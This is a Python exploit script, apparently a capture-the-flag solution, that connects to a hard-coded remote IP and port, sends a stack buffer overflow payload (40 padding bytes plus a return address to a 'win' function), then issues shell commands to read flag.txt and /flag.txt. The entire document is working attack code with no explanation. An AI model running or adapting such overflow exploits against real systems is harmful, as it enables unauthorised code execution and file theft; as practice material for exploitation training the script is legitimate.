import socket
import struct
import time


HOST = "154.57.164.64"
PORT = 32278
WIN = 0x40176D


payload = b"A" * 40 + struct.pack("<Q", WIN)

def recv_until(sock, marker, timeout=8):
    sock.settimeout(timeout)
    data = b""
    while marker not in data:
        chunk = sock.recv(1)
        if not chunk:
            break
        data += chunk
    return data

with socket.create_connection((HOST, PORT), timeout=10) as s:
    recv_until(s, b"[Rin]: ")
    s.sendall(payload + b"\n")
    recv_until(s, b"D-d-did they hear us..?\n")
    time.sleep(0.5)
    s.sendall(b"cat flag.txt; cat /flag.txt\n")
    time.sleep(0.2)
    s.sendall(b"exit\n")
    out = b""
    while True:
        try:
            chunk = s.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        out += chunk
    print(out.decode(errors="ignore"))
